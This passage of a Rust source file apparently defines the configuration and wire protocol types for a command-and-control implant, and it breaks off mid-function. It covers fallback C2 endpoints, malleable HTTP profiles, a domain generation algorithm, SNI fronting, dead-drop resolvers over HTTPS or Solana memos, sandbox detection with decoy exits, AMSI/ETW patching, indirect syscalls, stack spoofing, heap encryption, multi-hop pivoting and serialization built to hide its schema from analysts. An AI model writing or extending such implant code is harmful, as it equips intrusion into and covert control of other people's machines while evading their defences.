// src/common.rs
use crate::strcrypt_rt;
use strcrypt::aes_str;
use serde::{Deserialize, Serialize};
use chrono::{DateTime, Utc};
use tokio::sync::{mpsc, oneshot};
use std::net::SocketAddr;
use std::sync::Arc;
use std::collections::HashMap;
use dashmap::DashMap;
use ed25519_dalek::SigningKey;

/// A network interface reported by the agent during registration.
/// Used for topology inference on the server side.
///
/// Serde: positional seq [name, addresses, flags] - no field names in binary.
#[derive(Debug, Clone, Default)]
pub struct NetworkInterface {
    pub name: String,
    /// CIDR-notation addresses, e.g. ["192.168.1.5/24", "fe80::1/64"]
    pub addresses: Vec<String>,
    /// Human-readable interface flags, e.g. ["UP", "RUNNING"]
    pub flags: Vec<String>,
}

/// Serde: u8 variant index (Tls=0, TcpPlain=1, NamedPipe=2, Http=3, Https=4,
/// Wss=5).
#[derive(Debug, Clone, PartialEq)]
pub enum TransportProtocol {
    Tls,
    TcpPlain,
    NamedPipe,
    Http,
    Https,
    /// WebSocket over TLS. Same pinned-CA TLS stack as `Tls`; the WebSocket
    /// layer adds message framing and an HTTP-shaped upgrade so the stream
    /// rides CDN/reverse-proxy infrastructure. Server-speaks-first opening.
    Wss,
}

impl Default for TransportProtocol {
    fn default() -> Self { TransportProtocol::Tls }
}

/// Proxy configuration for HTTP(S) transport.
/// Serde: positional seq [use_system, url, username, password].
#[derive(Debug, Clone)]
pub struct ProxyConfig {
    /// Use system proxy settings (default: true)
    pub use_system: bool,
    /// Explicit proxy URL (e.g. "http://proxy.corp.com:8080")
    pub url: String,
    /// Proxy username for Basic/NTLM auth
    pub username: String,
    /// Proxy password
    pub password: String,
}

impl Default for ProxyConfig {
    fn default() -> Self {
        Self {
            use_system: true,
            url: String::new(),
            username: String::new(),
            password: String::new(),
        }
    }
}

fn default_true() -> bool { true }

// [NEW] Transformation Steps for Data
// Serde: seq [tag] for Base64=0 / Hex=1, seq [tag, payload] for
// Mask=2 (Vec<u8>), Prepend=3 (String), Append=4 (String).
#[derive(Debug, Clone)]
pub enum TransformStep {
    Base64,
    Hex,
    Mask(Vec<u8>), // Per-profile XOR key (multi-byte)
    Prepend(String),
    Append(String),
}

// [NEW] HTTP Configuration Block (GET/POST)
// Serde: positional seq [uris, headers, data_transform].
#[derive(Debug, Clone)]
pub struct HttpBlock {
    pub uris: Vec<String>,
    pub headers: HashMap<String, String>,
    pub data_transform: Vec<TransformStep>, // How to process C2 data before sending
}

impl Default for HttpBlock {
    fn default() -> Self {
        HttpBlock {
            uris: vec!["/default".into()],
            headers: HashMap::new(),
            data_transform: vec![],
        }
    }
}

// [NEW] The Malleable Profile Root
// Serde: positional seq [name, user_agent, http_get, http_post, format_http].
#[derive(Debug, Clone)]
pub struct MalleableProfile {
    pub name: String,
    pub user_agent: String,
    pub http_get: HttpBlock,
    pub http_post: HttpBlock,
    // Determines if we strictly enforce HTTP/1.1 formatting over the raw stream
    pub format_http: bool, 
}

impl Default for MalleableProfile {
    fn default() -> Self {
        // The typed config tree has no malleable-profile section; these
        // default strings stay here (gap reported for config-core).
        MalleableProfile {
            name: "default".into(),
            user_agent: aes_str!("Mozilla/5.0"),
            http_get: HttpBlock::default(),
            http_post: HttpBlock::default(),
            format_http: false, // Default is raw TCP
        }
    }
}

// ── Fallback Endpoint Configuration ─────────────────────────────────────

/// A single C2 endpoint the agent can connect to.
/// Serde: positional seq [host, port, transport, profile, proxy, priority,
/// weight, max_failures]; trailing elements fall back to the old serde
/// defaults (transport=tls, profile/proxy=None, priority=0, weight=1,
/// max_failures=5).
#[derive(Debug, Clone)]
pub struct FallbackEndpoint {
    pub host: String,
    pub port: u16,
    pub transport: TransportProtocol,
    /// Optional per-endpoint malleable profile override.
    pub profile: Option<MalleableProfile>,
    /// Optional per-endpoint proxy override.
    pub proxy: Option<ProxyConfig>,
    /// Priority (lower = tried first in Priority/Failover strategies).
    pub priority: u32,
    /// Weight for Random strategy (higher = more likely).
    pub weight: u32,
    /// Mark endpoint dead after this many consecutive failures.
    pub max_failures: u32,
}

fn default_weight() -> u32 { 1 }
fn default_max_failures() -> u32 { 5 }

/// Strategy for selecting which endpoint to try.
/// Serde: u8 variant index (RoundRobin=0, Random=1, Priority=2, Failover=3).
#[derive(Debug, Clone, PartialEq)]
pub enum FallbackStrategy {
    /// Cycle through endpoints in order, looping back to start.
    RoundRobin,
    /// Pick a random endpoint, weighted by `weight` field.
    Random,
    /// Always try lowest-priority first; fall to next on failure.
    Priority,
    /// Use first endpoint until it fails N times, then move to next permanently.
    Failover,
}

impl Default for FallbackStrategy {
    fn default() -> Self { FallbackStrategy::Priority }
}

/// Full fallback configuration.
/// Serde: positional seq [endpoints, strategy, dead_time_secs]; trailing
/// defaults: endpoints=[], strategy=priority, dead_time_secs=300.
#[derive(Debug, Clone, Default)]
pub struct FallbackConfig {
    pub endpoints: Vec<FallbackEndpoint>,
    pub strategy: FallbackStrategy,
    /// Seconds to skip a dead endpoint before retrying it.
    pub dead_time_secs: u64,
}

fn default_dead_time() -> u64 { 300 }


/// Wire default for a hello that omits task_batch_size ("when the server
/// does not say otherwise"): the typed agent config value (default 10).
fn default_task_batch_size() -> usize {
    crate::config::config().agent.default_task_batch_size as usize
}

// ── DGA configuration ────────────────────────────────────────────────────────

/// Configuration for the Domain Generation Algorithm.
/// When present in `C2Config.dga`, the agent automatically appends
/// algorithmically-generated C2 domains to its fallback endpoint list.
/// Both the agent and operator compute the same domain list from the same
/// seed, so the operator knows which domains to register before each window.
///
/// Serde: positional seq [seed, window_secs, count, tlds,
/// max_failures_per_domain]; trailing defaults: window=86400, count=16,
/// tlds=[com,net,org], max_failures_per_domain=3.
#[derive(Debug, Clone, PartialEq)]
pub struct DgaConfig {
    /// Per-campaign secret embedded at build time.
    pub seed: u64,
    /// How many seconds each domain set is valid. Default: 86400 (1 day).
    pub window_secs: u64,
    /// Number of domains to generate per window.
    pub count: u32,
    /// TLDs to sample from, e.g. ["com", "net", "org"].
    pub tlds: Vec<String>,
    /// Max consecutive failures before a DGA-generated domain is marked dead.
    pub max_failures_per_domain: u32,
}

fn default_dga_window()       -> u64         { 86400 }
fn default_dga_count()        -> u32         { 16 }
fn default_dga_tlds()         -> Vec<String> { vec!["com".into(), "net".into(), "org".into()] }
fn default_dga_max_failures() -> u32         { 3 }

// ── Evasion / guardrail defaults ─────────────────────────────────────────────

// Default is deliberately the plain sleep: the ekko fiber/heap-encryption
// path has a fatal defect on Windows - the process silently exits(0) at
// the first passive teardown (observed: every connection loss killed the
// agent instead of reconnecting; plain-sleep A/B build reconnects fine).
// Operators can still opt into ekko explicitly via --sleep-mask ekko.
fn default_sleep_mask() -> String { aes_str!("none") }

// ─────────────────────────────────────────────────────────────────────────────

/// Serde: positional seq in declaration order; missing trailing elements
/// fall back to the same defaults the old #[serde(default ...)] attributes
/// used. Fields 0-3 (transport, profile, proxy, fallback) and 12-32 have
/// defaults; fields 4-11 (server_public_key .. jitter_max) are required.
#[derive(Debug, Clone)]
pub struct C2Config {
    pub transport: TransportProtocol,
    
    pub profile: MalleableProfile, 

    pub proxy: ProxyConfig,

    /// Fallback endpoints. If empty, `c2_host`/`tunnel_port` is the only endpoint.
    pub fallback: FallbackConfig,

    pub server_public_key: String,
    pub hash_salt: String,
    /// Primary endpoint host (always used as first fallback if fallback.endpoints is empty).
    pub c2_host: String,
    pub build_id: String,
    /// Primary endpoint port.
    pub tunnel_port: u16,
    pub sleep_interval: u64,
    pub jitter_min: u32,
    pub jitter_max: u32,
    pub bloat_mb: u64,
    pub debug: bool,
    pub kill_date: Option<i64>,
    /// Per-build shared secret for handshake authentication (base64).
    /// Agent proves knowledge of this key via HMAC during session setup.
    pub challenge_key: String,
    /// SNI hostname to advertise in the TLS ClientHello, overriding c2_host.
    /// The actual TCP connection still goes to c2_host:tunnel_port.
    /// Set to a CDN or cloud hostname to blend with normal TLS traffic.
    pub sni_override: Option<String>,
    /// ALPN protocols to advertise in the TLS ClientHello.
    /// Safe default: ["http/1.1"]. Do not advertise "h2" unless you speak HTTP/2.
    pub alpn_protocols: Vec<String>,
    /// When true the agent operates in hibernation mode: connect, claim a
    /// batch of queued tasks, execute, disconnect, sleep - never persists.
    pub hibernation_mode: bool,
    /// Maximum tasks claimed per hibernation check-in. Default 10.
    pub task_batch_size: usize,
    /// Optional Domain Generation Algorithm config. When set, the agent generates
    /// additional C2 hostnames each window as low-priority fallback endpoints.
    pub dga: Option<DgaConfig>,

    /// Allowlist of parent process image names that are considered legitimate
    /// spawn paths for this build (e.g. ["explorer.exe", "svchost.exe"]).
    ///
    /// At startup the agent resolves its own parent via NtQueryInformationProcess
    /// and QueryFullProcessImageNameW. If the parent's filename is NOT in this
    /// list, the agent runs the decoy routine and exits.
    ///
    /// Rationale: sandbox/detonation environments and analysis tools almost
    /// always have anomalous parent chains. Knowing the expected delivery
    /// path at build time (e.g. a dropper spawned from Word, or a service
    /// installed via svchost) lets you bake a lightweight, zero-noise check
    /// directly into the binary.
    ///
    /// Leave empty (default) to disable - the check is a no-op when the
    /// list is empty, so existing configs need no changes.
    pub valid_parents: Vec<String>,

    // ── Evasion ───────────────────────────────────────────────────────────────
    //
    // All evasion fields default to the most aggressive safe values so that
    // legacy configs (built before this feature existed) get full evasion
    // without any config migration.

    /// Sleep masking algorithm to use during beacon sleep windows.
    /// "ekko" - Ekko ROP-based timer-masked sleep (Windows only; no-op on Linux).
    /// "spoofed-stack" - Stack spoofing without the Ekko timer mask.
    pub sleep_mask: String,

    /// Use indirect syscall stubs (Heaven's Gate / SysWhispers-style) instead
    /// of calling ntdll exports directly. Reduces userland hook surface.
    /// Windows only; no-op on Linux/macOS.
    pub indirect_syscalls: bool,

    /// Spoof the thread call-stack to a plausible kernel32/ntdll frame chain
    /// before every sleep, then restore it on wake. Defeats stack-walking
    /// heuristics in memory scanners.
    /// Windows only; no-op on Linux/macOS.
    pub stack_spoof: bool,

    /// Byte-patch AMSI (amsi.dll!AmsiScanBuffer) and ETW
    /// (ntdll!EtwEventWrite) on startup to suppress scan and telemetry hooks.
    /// Windows only; no-op on Linux/macOS.
    pub patch_amsi_etw: bool,

    /// Encrypt the process heap with AES-256-GCM while the agent is sleeping,
    /// then decrypt on wake. Defeats heap-scanning memory forensics.
    /// Windows only; no-op on Linux/macOS.
    pub heap_encrypt: bool,

    // ── Execution guardrails ──────────────────────────────────────────────────
    //
    // All guardrail fields default to permissive (empty / 0 / false) so that
    // existing configs remain unaffected.

    /// Glob pattern the AD domain name must match at runtime (case-insensitive).
    /// e.g. "CORP*" or "*.example.com".
    /// Empty string (default) disables the check - agent runs on any domain.
    pub guard_domain: String,

    /// Glob pattern the machine hostname must match at runtime (case-insensitive).
    /// e.g. "DESKTOP-*" or "WKS??".
    /// Empty string (default) disables the check - agent runs on any hostname.
    pub guard_hostname: String,

    /// Hour of day (0-23, local time) before which the agent must not run.
    /// Together with `guard_hour_end` this forms an active-hours window.
    /// Both 0 (default) disables the time-window check entirely.
    pub guard_hour_start: u8,

    /// Hour of day (0-23, local time) after which the agent must not run.
    /// Together with `guard_hour_start` this forms an active-hours window.
    /// Both 0 (default) disables the time-window check entirely.
    pub guard_hour_end: u8,

    /// When true the agent exits immediately if it detects it is running as
    /// SYSTEM (Windows) or UID 0 / root (Linux/macOS). Useful for builds
    /// that are not expected to be elevated and want to avoid sandbox traps.
    pub guard_no_system: bool,

    // ── Pivot auto-cascade ────────────────────────────────────────────────────

    /// When set, the agent automatically starts a TCP pivot listener on this
    /// port immediately after a successful session handshake completes.
    ///
    /// Use this to pre-wire multi-hop chains at build time without requiring
    /// the operator to manually issue pivot:listener_tcp on each intermediate
    /// hop after it connects.
    ///
    /// Example 4-hop chain:
    /// hop1 agent: auto_pivot_port = None (direct session; operator starts
    /// its listener manually with: pivot:listener_tcp 5001)
    /// hop2 agent: auto_pivot_port = Some(5002) ← starts :5002 on connect
    /// hop3 agent: auto_pivot_port = Some(5003) ← starts :5003 on connect
    /// hop4 agent: auto_pivot_port = None ← leaf node, no downstream
    ///
    /// The listener starts in a detached background task immediately after the
    /// handshake completes, so it is ready before downstream agents reach their
    /// first reconnect attempt (assuming a reasonable initial_delay / retry
    /// window in the downstream fallback profile).
    ///
    /// Leave as None (default) to disable - the check is a no-op and existing
    /// configs need no changes.
    pub auto_pivot_port: Option<u16>,

    // ── A7: identity, dead-drop, self-update, geo tag ────────────────────
    //
    // All fields default to off/empty so legacy configs and older packed
    // blobs (pack version 0x01) load unchanged.

    /// Optional country/region tag reported in the hello metadata for fleet
    /// segmentation. Empty (default) = not reported. The RCM_COUNTRY
    /// environment variable overrides this at agent runtime.
    pub country: String,

    /// Per-machine enrollment identity mode:
    /// "" / "off" - disabled; the agent authenticates with the build
    /// challenge_key HMAC only (legacy posture, unchanged).
    /// "persist" - generate an ed25519 keypair on first run and persist
    /// it in the agent data dir (mode 0600).
    /// "derive" - derive the keypair deterministically via
    /// HKDF-SHA256(secret=hwid, salt=machine-id); nothing
    /// touches the disk.
    /// "ephemeral"- fresh random keypair per process start.
    /// The RCM_ENROLL_MODE environment variable overrides this at runtime.
    pub enroll_mode: String,

    /// Dead-drop backup-C2 resolver config. None (default) disables
    /// re-resolution entirely.
    pub dead_drop: Option<DeadDropConfig>,

    /// Seconds the old process waits for the updated binary to report a
    /// healthy boot before rolling back to the .bak copy (Windows
    /// child-and-handoff path). Default 60.
    pub update_health_timeout_secs: u64,

    // ── Sandbox decoy override (builder-baked) ───────────────────────────────
    //
    // Additive trailing fields: None on legacy configs/blobs, so existing
    // agents behave exactly as before (hardcoded decoy exit).

    /// Builder-baked sandbox policy override ("decoy" | "quiet-exit" |
    /// "self-remove" | "ignore"). When Some, this wins over the agent's
    /// RCM_SANDBOX_POLICY env var and the config-file [selfdefense] section.
    /// None (default) = no builder override.
    pub sandbox_policy: Option<String>,

    /// Builder-baked decoy message printed to stderr under the "decoy"
    /// policy. When Some, this wins over RCM_DECOY_MESSAGE and the config
    /// file. Some("") is legal and makes the decoy a silent exit(1).
    pub decoy_message: Option<String>,
}

// ... (Rest of common.rs remains the same: ClientHello, SecuredCommand, etc.)
/// Serde: positional seq [hostname, os, computer_id, exe_id, build_id,
/// auth_hmac, reg_timestamp, interfaces, hibernation_mode, task_batch_size,
/// country, enroll_pubkey, enroll_sig, dep_report]. Trailing elements
/// 10-13 are optional: country/enroll_pubkey/enroll_sig default to empty
/// strings and dep_report to None, so hellos from older builds still parse
/// (and older servers ignore the extra trailing elements).
#[derive(Debug)]
pub struct ClientHello {
    pub hostname: String,
    pub os: String,
    pub computer_id: String,
    pub exe_id: String,
    pub build_id: String,
    /// HMAC-SHA256(challenge_key, build_id || exe_id || reg_timestamp) - proves
    /// agent has the build secret. Includes a timestamp to prevent replay attacks.
    /// Empty string for legacy builds without challenge_key.
    pub auth_hmac: String,
    /// ISO-8601 registration timestamp included in the HMAC to prevent replays.
    pub reg_timestamp: String,
    /// Network interfaces reported for topology inference.
    pub interfaces: Vec<NetworkInterface>,
    /// Agent is operating in hibernation mode (connect -> tasks -> disconnect -> sleep).
    pub hibernation_mode: bool,
    /// Maximum tasks to claim per hibernation check-in.
    pub task_batch_size: usize,
    /// Optional operator-assigned country/region tag (RCM_COUNTRY env or
    /// build config; empty = not set). Fleet segmentation label only.
    pub country: String,
    /// Base64 ed25519 enrollment public key of this machine. Empty for
    /// legacy agents that still authenticate with the shared HMAC only.
    pub enroll_pubkey: String,
    /// Base64 ed25519 signature over the enrollment challenge
    /// (nonce || pubkey || build_id). HTTP transport only; the raw-stream
    /// transports answer the enrollment challenge inline on the socket.
    pub enroll_sig: String,
    /// Dependency capability set report (dep ABI, platform, capabilities,
    /// cached deps). None for builds that predate the dependency system.
    pub dep_report: Option<DepReport>,
}

/// Dependency capability set report attached to ClientHello.
///
/// Serde: named JSON object {"dep_abi","platform","capabilities",
/// "cached_deps"} per the dependency-system contract (it is nested inside
/// the positional ClientHello seq as one element).
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct DepReport {
    pub dep_abi: String,
    pub platform: String,
    pub capabilities: Vec<String>,
    pub cached_deps: Vec<CachedDep>,
}

/// One cached dep summary inside DepReport.
///
/// Serde: named JSON object {"id","version","sha256"}.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct CachedDep {
    pub id: String,
    pub version: String,
    pub sha256: String,
}

/// Agent -> server dependency ledger event (tasking message "dep_event").
/// Session-agnostic; the server attaches the session when it records the
/// event.
///
/// Serde: named JSON object {"type","id","version","event","sha256"} per
/// the dependency-system contract.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct DepEvent {
    pub r#type: String,
    pub id: String,
    pub version: String,
    pub event: String,
    pub sha256: String,
}

/// Server sends this after receiving ClientHello to prove it holds the
/// signing key and to challenge the agent to prove it has the build secret.
/// Serde: positional seq [nonce, server_proof].
#[derive(Debug)]
pub struct HandshakeChallenge {
    pub nonce: String,           // Random 32-byte hex
    pub server_proof: String,    // ed25519 signature of nonce (proves server has private key)
}

/// Agent responds with HMAC proof that it holds the challenge_key.
/// Serde: positional seq [hmac].
#[derive(Debug)]
pub struct HandshakeResponse {
    pub hmac: String, // HMAC-SHA256(challenge_key, nonce || build_id), base64
}

// ── Enrollment (per-machine ed25519 identity) ────────────────────────────
//
// After the build-secret handshake, the server challenges agents that
// presented an enroll_pubkey in their hello to prove possession of the
// matching private key. The signed payload is nonce || pubkey || build_id
// (see enroll::signing_bytes). Legacy agents without a key skip the whole
// exchange and keep working unchanged.

/// Server -> agent enrollment challenge.
/// Serde: positional seq [nonce].
#[derive(Debug)]
pub struct EnrollChallenge {
    /// Random 32-byte nonce, hex-encoded. Single-use on the HTTP path.
    pub nonce: String,
}

/// Agent -> server enrollment proof.
/// Serde: positional seq [pubkey, signature].
#[derive(Debug)]
pub struct EnrollResponse {
    /// Base64 ed25519 public key (must match the hello's enroll_pubkey).
    pub pubkey: String,
    /// Base64 ed25519 signature over nonce || pubkey || build_id.
    pub signature: String,
}

// ── Self-update manifest ─────────────────────────────────────────────────

/// Signed description of an agent update package. The signature covers the
/// canonical form (see `canonical_bytes`) with the build's ed25519 signing
/// key - the same key that signs SecuredCommands, so the agent needs no new
/// key material to authenticate updates.
///
/// Serde: positional seq [version, sha256, signature, target_os,
/// target_arch, dep_abi].
#[derive(Debug, Clone)]
pub struct UpdateManifest {
    /// New agent version string (free-form, operator-chosen).
    pub version: String,
    /// Hex SHA-256 of the update payload bytes.
    pub sha256: String,
    /// Base64 ed25519 signature over `canonical_bytes()`.
    pub signature: String,
    /// Target OS the payload was built for (std::env::consts::OS spelling).
    pub target_os: String,
    /// Target CPU architecture (std::env::consts::ARCH spelling).
    pub target_arch: String,
    /// Dependency ABI of the payload (cfg target_env: gnu/musl/msvc/...).
    pub dep_abi: String,
}

impl UpdateManifest {
    /// Canonical signed byte form. Length-prefixing is unnecessary here
    /// because every field is a self-delimiting hex/base64/token string and
    /// the field order is fixed.
    pub fn canonical_bytes(&self) -> Vec<u8> {
        format!("RCM-UPDATE/1|{}|{}|{}|{}|{}",
            self.version, self.sha256, self.target_os, self.target_arch, self.dep_abi)
            .into_bytes()
    }
}

// ── Dead-drop backup-C2 resolver configuration ───────────────────────────

/// Dead-drop resolver configuration embedded in the agent config.
/// When present, the agent re-resolves backup C2 endpoints from public
/// infrastructure after the primary C2 goes quiet, and feeds them into the
/// fallback manager as low-priority endpoints.
///
/// Serde: positional seq [kind, urls, account, token, refresh_secs];
/// trailing defaults: urls=[], account="", token="", refresh_secs=1800.
#[derive(Debug, Clone, Default)]
pub struct DeadDropConfig {
    /// Resolver kind: "https" (fetch a JSON/line list from dead-drop URLs)
    /// or "solana" (encrypted memos in Solana transactions; requires the
    /// dep-solana cargo feature at build time).
    pub kind: String,
    /// Dead-drop URLs (kind=https) fetched in order with retry/backoff.
    pub urls: Vec<String>,
    /// Resolver account/address (kind=solana: the watched address).
    pub account: String,
    /// Memo decryption token (kind=solana: AES key = SHA-256(token)).
    pub token: String,
    /// Minimum seconds between re-resolution attempts. Default 1800.
    pub refresh_secs: u64,
}

fn default_dead_drop_refresh() -> u64 { 1800 }

fn default_update_health_timeout() -> u64 { 60 }

/// Serde: positional seq [session_id, counter, nonce, timestamp (RFC3339
/// string), command, signature].
#[derive(Debug)]
pub struct SecuredCommand {
    pub session_id: String,
    pub counter: u64,
    pub nonce: u64,
    pub timestamp: DateTime<Utc>,
    pub command: String,
    pub signature: String,
}

impl SecuredCommand {
    pub fn get_signable_bytes(&self) -> Vec<u8> {
        format!("{}:{}:{}:{}:{}", 
            self.session_id, self.counter, self.nonce, 
            self.timestamp.to_rfc3339(), self.command
        ).into_bytes()
    }
}

/// Serde: positional seq [request_id, output, error, exit_code].
#[derive(Debug, Clone)]
pub struct CommandResponse {
    pub request_id: u64,
    pub output: String,
    pub error: String,
    pub exit_code: i32,
}

/// Serde: positional seq [stream_id, destination, source, data, metadata].
#[derive(Debug, Clone)]
pub struct PivotFrame {
    pub stream_id: u32,
    pub destination: u32,
    pub source: u32,
    pub data: Vec<u8>,
    pub metadata: String,
}

// ── Manual SEQ-based serde impls (no field names in the binary) ─────────────
//
// Every type that crosses the agent wire or is embedded in the agent binary
// serializes as a positional sequence in struct declaration order (enums as
// a u8 variant index). Derived serde would embed every field/variant name as
// a static string, leaking the whole schema into the release binary.
//
// Deserialization contract: elements are read in the SAME order; missing
// trailing elements fall back to the SAME defaults the old
// #[serde(default = ...)] attributes used; a missing element with no default
// is an error ("truncated"). Expecting strings are deliberately generic so
// serde error messages don't leak type names either.

use serde::ser::SerializeSeq;
use serde::de::{self, SeqAccess, Visitor};
use std::fmt;

fn truncated<E: de::Error>() -> E { de::Error::custom("truncated") }
fn bad_variant<E: de::Error>() -> E { de::Error::custom("bad variant") }

impl Serialize for NetworkInterface {
    fn serialize<S: serde::Serializer>(&self, serializer: S) -> Result<S::Ok, S::Error> {
        let mut seq = serializer.serialize_seq(None)?;
        seq.serialize_element(&self.name)?;
        seq.serialize_element(&self.addresses)?;
        seq.serialize_element(&self.flags)?;
        seq.end()
    }
}

impl<'de> Deserialize<'de> for NetworkInterface {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        struct V;
        impl<'de> Visitor<'de> for V {
            type Value = NetworkInterface;
            fn expecting(&self, f: &mut fmt::Formatter) -> fmt::Result { f.write_str("seq") }
            fn visit_seq<A: SeqAccess<'de>>(self, mut s: A) -> Result<Self::Value, A::Error> {
                Ok(NetworkInterface {
                    name: s.next_element()?.ok_or_else(truncated)?,
                    addresses: s.next_element()?.ok_or_else(truncated)?,
                    flags: s.next_element()?.ok_or_else(truncated)?,
                })
            }
        }
        deserializer.deserialize_seq(V)
    }
}

impl Serialize for TransportProtocol {
    fn serialize<S: serde::Serializer>(&self, serializer: S) -> Result<S::Ok, S::Error> {
        serializer.serialize_u8(match self {
            TransportProtocol::Tls => 0,
            TransportProtocol::TcpPlain => 1,
            TransportProtocol::NamedPipe => 2,
            TransportProtocol::Http => 3,
            TransportProtocol::Https => 4,
            TransportProtocol::Wss => 5,
        })
    }
}

impl<'de> Deserialize<'de> for TransportProtocol {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        struct V;
        impl<'de> Visitor<'de> for V {
            type Value = TransportProtocol;
            fn expecting(&self, f: &mut fmt::Formatter) -> fmt::Result { f.write_str("u8") }
            fn visit_u8<E: de::Error>(self, v: u8) -> Result<Self::Value, E> {
                Ok(match v {
                    0 => TransportProtocol::Tls,
                    1 => TransportProtocol::TcpPlain,
                    2 => TransportProtocol::NamedPipe,
                    3 => TransportProtocol::Http,
                    4 => TransportProtocol::Https,
                    5 => TransportProtocol::Wss,
                    _ => return Err(bad_variant()),
                })
            }
            fn visit_u64<E: de::Error>(self, v: u64) -> Result<Self::Value, E> {
                if v <= u8::MAX as u64 { self.visit_u8(v as u8) } else { Err(bad_variant()) }
            }
            fn visit_i64<E: de::Error>(self, v: i64) -> Result<Self::Value, E> {
                if v >= 0 && v <= u8::MAX as i64 { self.visit_u8(v as u8) } else { Err(bad_variant()) }
            }
        }
        deserializer.deserialize_u8(V)
    }
}

impl Serialize for ProxyConfig {
    fn serialize<S: serde::Serializer>(&self, serializer: S) -> Result<S::Ok, S::Error> {
        let mut seq = serializer.serialize_seq(None)?;
        seq.serialize_element(&self.use_system)?;
        seq.serialize_element(&self.url)?;
        seq.serialize_element(&self.username)?;
        seq.serialize_element(&self.password)?;
        seq.end()
    }
}

impl<'de> Deserialize<'de> for ProxyConfig {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        struct V;
        impl<'de> Visitor<'de> for V {
            type Value = ProxyConfig;
            fn expecting(&self, f: &mut fmt::Formatter) -> fmt::Result { f.write_str("seq") }
            fn visit_seq<A: SeqAccess<'de>>(self, mut s: A) -> Result<Self::Value, A::Error> {
                Ok(ProxyConfig {
                    use_system: s.next_element()?.unwrap_or_else(default_true),
                    url: s.next_element()?.unwrap_or_default(),
                    username: s.next_element()?.unwrap_or_default(),
                    password: s.next_element()?.unwrap_or_default(),
                })
            }
        }
        deserializer.deserialize_seq(V)
    }
}

impl Serialize for TransformStep {
    fn serialize<S: serde::Serializer>(&self, serializer: S) -> Result<S::Ok, S::Error> {
        let mut seq = serializer.serialize_seq(None)?;
        match self {
            TransformStep::Base64 => { seq.serialize_element(&0u8)?; }
            TransformStep::Hex => { seq.serialize_element(&1u8)?; }
            TransformStep::Mask(key) => {
                seq.serialize_element(&2u8)?;
                seq.serialize_element(key)?;
            }
            TransformStep::Prepend(p) => {
                seq.serialize_element(&3u8)?;
                seq.serialize_element(p)?;
            }
            TransformStep::Append(p) => {
                seq.serialize_element(&4u8)?;
                seq.serialize_element(p)?;
            }
        }
        seq.end()
    }
}

impl<'de> Deserialize<'de> for TransformStep {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        struct V;
        impl<'de> Visitor<'de> for V {
            type Value = TransformStep;
            fn expecting(&self, f: &mut fmt::Formatter) -> fmt::Result { f.write_str("seq") }
            fn visit_seq<A: SeqAccess<'de>>(self, mut s: A) -> Result<Self::Value, A::Error> {
                let tag: u8 = s.next_element()?.ok_or_else(truncated)?;
                Ok(match tag {
                    0 => TransformStep::Base64,
                    1 => TransformStep::Hex,
                    2 => TransformStep::Mask(s.next_element()?.ok_or_else(truncated)?),
                    3 => TransformStep::Prepend(s.next_element()?.ok_or_else(truncated)?),
                    4 => TransformStep::Append(s.next_element()?.ok_or_else(truncated)?),
                    _ => return Err(bad_variant()),
                })
            }
        }
        deserializer.deserialize_seq(V)
    }
}

impl Serialize for HttpBlock {
    fn serialize<S: serde::Serializer>(&self, serializer: S) -> Result<S::Ok, S::Error> {
        let mut seq = serializer.serialize_seq(None)?;
        seq.serialize_element(&self.uris)?;
        seq.serialize_element(&self.headers)?;
        seq.serialize_element(&self.data_transform)?;
        seq.end()
    }
}

impl<'de> Deserialize<'de> for HttpBlock {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        struct V;
        impl<'de> Visitor<'de> for V {
            type Value = HttpBlock;
            fn expecting(&self, f: &mut fmt::Formatter) -> fmt::Result { f.write_str("seq") }
            fn visit_seq<A: SeqAccess<'de>>(self, mut s: A) -> Result<Self::Value, A::Error> {
                Ok(HttpBlock {
                    uris: s.next_element()?.ok_or_else(truncated)?,
                    headers: s.next_element()?.ok_or_else(truncated)?,
                    data_transform: s.next_element()?.ok_or_else(truncated)?,
                })
            }
        }
        deserializer.deserialize_seq(V)
    }
}

impl Serialize for MalleableProfile {
    fn serialize<S: serde::Serializer>(&self, serializer: S) -> Result<S::Ok, S::Error> {
        let mut seq = serializer.serialize_seq(None)?;
        seq.serialize_element(&self.name)?;
        seq.serialize_element(&self.user_agent)?;
        seq.serialize_element(&self.http_get)?;
        seq.serialize_element(&self.http_post)?;
        seq.serialize_element(&self.format_http)?;
        seq.end()
    }
}

impl<'de> Deserialize<'de> for MalleableProfile {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        struct V;
        impl<'de> Visitor<'de> for V {
            type Value = MalleableProfile;
            fn expecting(&self, f: &mut fmt::Formatter) -> fmt::Result { f.write_str("seq") }
            fn visit_seq<A: SeqAccess<'de>>(self, mut s: A) -> Result<Self::Value, A::Error> {
                Ok(MalleableProfile {
                    name: s.next_element()?.ok_or_else(truncated)?,
                    user_agent: s.next_element()?.ok_or_else(truncated)?,
                    http_get: s.next_element()?.ok_or_else(truncated)?,
                    http_post: s.next_element()?.ok_or_else(truncated)?,
                    format_http: s.next_element()?.ok_or_else(truncated)?,
                })
            }
        }
        deserializer.deserialize_seq(V)
    }
}

impl Serialize for FallbackEndpoint {
    fn serialize<S: serde::Serializer>(&self, serializer: S) -> Result<S::Ok, S::Error> {
        let mut seq = serializer.serialize_seq(None)?;
        seq.serialize_element(&self.host)?;
        seq.serialize_element(&self.port)?;
        seq.serialize_element(&self.transport)?;
        seq.serialize_element(&self.profile)?;
        seq.serialize_element(&self.proxy)?;
        seq.serialize_element(&self.priority)?;
        seq.serialize_element(&self.weight)?;
        seq.serialize_element(&self.max_failures)?;
        seq.end()
    }
}

impl<'de> Deserialize<'de> for FallbackEndpoint {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        struct V;
        impl<'de> Visitor<'de> for V {
            type Value = FallbackEndpoint;
            fn expecting(&self, f: &mut fmt::Formatter) -> fmt::Result { f.write_str("seq") }
            fn visit_seq<A: SeqAccess<'de>>(self, mut s: A) -> Result<Self::Value, A::Error> {
                Ok(FallbackEndpoint {
